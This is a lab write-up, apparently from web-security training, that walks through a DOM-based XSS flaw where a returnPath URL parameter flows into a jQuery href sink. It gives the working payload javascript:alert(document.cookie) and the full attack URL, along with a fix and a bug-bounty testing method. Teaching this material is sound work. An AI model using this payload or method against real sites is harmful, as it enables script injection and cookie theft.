## Lab Information

- **Type:** DOM-based XSS
    
- **Source:** `location.search`
    
- **Parameter:** `returnPath`
    
- **Sink:** jQuery `.attr("href", ...)`
    
- **Context:** Anchor `href` attribute
    
- **Goal:** Make the **Back** link execute `alert(document.cookie)`
    

---

# 1. Lab Description

The application contains a **DOM-based Cross-Site Scripting vulnerability** in the feedback page.

The page uses jQuery to select the `Back` anchor and changes its `href` attribute using attacker-controlled data from the URL.

The vulnerable JavaScript is:

```javascript
$(function() {
    $('#backLink').attr(
        "href",
        (new URLSearchParams(window.location.search)).get('returnPath')
    );
});
```

The important point is that the value of `returnPath` is directly assigned to the `href` attribute.

---

# 2. Identify the Source

The source is:

```javascript
window.location.search
```

The application extracts the `returnPath` parameter:

```javascript
(new URLSearchParams(window.location.search)).get('returnPath')
```

Therefore, we control the value through:

```text
/feedback?returnPath=YOUR_INPUT
```

Example:

```text
/feedback?returnPath=/
```

---

# 3. Identify the Sink

The sink is:

```javascript
$('#backLink').attr("href", VALUE);
```

The jQuery:

```javascript
.attr()
```

method changes the `href` attribute of the selected anchor.

Conceptually, the page contains:

```html
<a id="backLink" href="/">Back</a>
```

After JavaScript processes our input, the `href` can become attacker-controlled.

---

# 4. Source → Sink

The complete data flow is:

```text
URL
 ↓
location.search
 ↓
URLSearchParams.get('returnPath')
 ↓
returnPath
 ↓
jQuery .attr("href", ...)
 ↓
#backLink
 ↓
href
```

This is the key DOM XSS chain.

---

# 5. Identify the Context

The sink is modifying:

```html
<a href="USER_INPUT">
```

Therefore, the context is:

```text
HTML attribute
        ↓
href
```

However, instead of escaping the HTML attribute, we can abuse the behavior of the `href` attribute itself.

---

# 6. Important Concept: `javascript:` URLs

An anchor's `href` can contain a URL.

One possible URL scheme is:

```text
javascript:
```

For example:

```text
javascript:alert(document.cookie)
```

When the link is activated, the browser can interpret the value as JavaScript.

Therefore, this becomes an XSS vector when an application places attacker-controlled data into an `href` without restricting the URL scheme.

---

# 7. Payload

The successful payload was:

```javascript
javascript:alert(document.cookie)
```

Injected through:

```text
/feedback?returnPath=javascript:alert(document.cookie)
```

---

# 8. What Happens Internally

The original JavaScript:

```javascript
$('#backLink').attr(
    "href",
    (new URLSearchParams(window.location.search)).get('returnPath')
);
```

receives:

```text
returnPath=javascript:alert(document.cookie)
```

So:

```javascript
.get('returnPath')
```

returns:

```text
javascript:alert(document.cookie)
```

Then jQuery effectively performs:

```javascript
$('#backLink').attr(
    "href",
    "javascript:alert(document.cookie)"
);
```

The resulting element is conceptually:

```html
<a id="backLink"
   href="javascript:alert(document.cookie)">
   Back
</a>
```

When the user clicks **Back**, the JavaScript executes:

```javascript
alert(document.cookie)
```

---

# 9. Complete Attack Flow

```text
/feedback?returnPath=javascript:alert(document.cookie)
                    ↓
              location.search
                    ↓
          URLSearchParams
                    ↓
              returnPath
                    ↓
          jQuery .attr()
                    ↓
               href=
                    ↓
       javascript:alert(document.cookie)
                    ↓
              User clicks Back
                    ↓
          alert(document.cookie)
```

---

# 10. Why This Is DOM XSS

The vulnerability exists in client-side JavaScript.

The important sequence is:

```text
Attacker-controlled URL
        ↓
Client-side JavaScript
        ↓
DOM modification
        ↓
JavaScript execution
```

The server does not need to reflect the payload into the HTML response.

That is why this is classified as:

**DOM-based XSS**

---

# 11. Why `alert(1)` Is Not the Main Point

If you tested:

```text
javascript:alert(1)
```

it would demonstrate JavaScript execution.

But the lab specifically requires:

```javascript
alert(document.cookie)
```

because it proves that attacker-controlled JavaScript can access data in the current document's JavaScript context.

---

# 12. Vulnerable Pattern

A dangerous pattern is:

```javascript
var url = new URLSearchParams(
    window.location.search
).get('returnPath');

$('#backLink').attr('href', url);
```

The problem is that the application trusts the URL supplied by the user.

An attacker can provide a non-HTTP URL scheme such as:

```text
javascript:
```

instead of a normal URL.

---

# 13. What a Secure Implementation Should Do

The application should not blindly assign arbitrary user-controlled values to `href`.

It should validate the URL scheme and only allow expected protocols, such as:

```text
https:
http:
```

For example, conceptually:

```javascript
if (url.startsWith('https://') || url.startsWith('http://')) {
    $('#backLink').attr('href', url);
}
```

A real implementation should use robust URL parsing and an allowlist rather than relying only on string checks.

---

# 14. Bug Bounty Methodology

When you find code similar to:

```javascript
element.attr('href', userInput)
```

or:

```javascript
element.href = userInput
```

investigate:

### 1. Find the source

Look for:

```javascript
location.search
location.hash
location.href
document.URL
```

### 2. Trace the value

Determine whether the value reaches:

```text
href
src
action
```

### 3. Identify the URL scheme

Test whether the application accepts:

```text
http://
https://
```

and whether dangerous schemes are filtered.

### 4. Test JavaScript URL behavior

In an authorized lab/test environment, determine whether:

```text
javascript:
```

is accepted.

### 5. Verify execution

Confirm that activating the affected element causes JavaScript execution.

---

# 15. Important Takeaway

This lab demonstrates that **XSS does not always require breaking out of an HTML attribute**.

Here:

```html
<a href="USER_INPUT">
```

we stayed inside the `href` attribute but controlled the **URL scheme**.

The attack was:

```text
Normal URL:
https://example.com

        ↓

Dangerous URL scheme:
javascript:alert(document.cookie)
```

---

# 16. Lab Checklist

-  Identify DOM XSS
    
-  Identify `location.search`
    
-  Identify `returnPath`
    
-  Identify jQuery `$()` selector
    
-  Identify `.attr()` sink
    
-  Identify `href` context
    
-  Understand URL schemes
    
-  Identify `javascript:` as dangerous
    
-  Inject `javascript:alert(document.cookie)`
    
-  Click the Back link
    
-  Execute JavaScript
    
-  Solve the lab
    

---

# 17. Final Payload

```text
javascript:alert(document.cookie)
```

Final URL:

```text
/feedback?returnPath=javascript:alert(document.cookie)
```

---

# 18. Core Pattern to Remember

```text
SOURCE
location.search
      ↓
URLSearchParams
      ↓
returnPath
      ↓
SINK
jQuery .attr("href", ...)
      ↓
URL scheme
      ↓
javascript:
      ↓
JavaScript execution
```

### Key Lesson

> When user-controlled data reaches an `href` sink, don't only think about HTML injection. Always consider whether the application allows an attacker-controlled URL scheme.

**Source → Sink → Context → URL Scheme → Execution**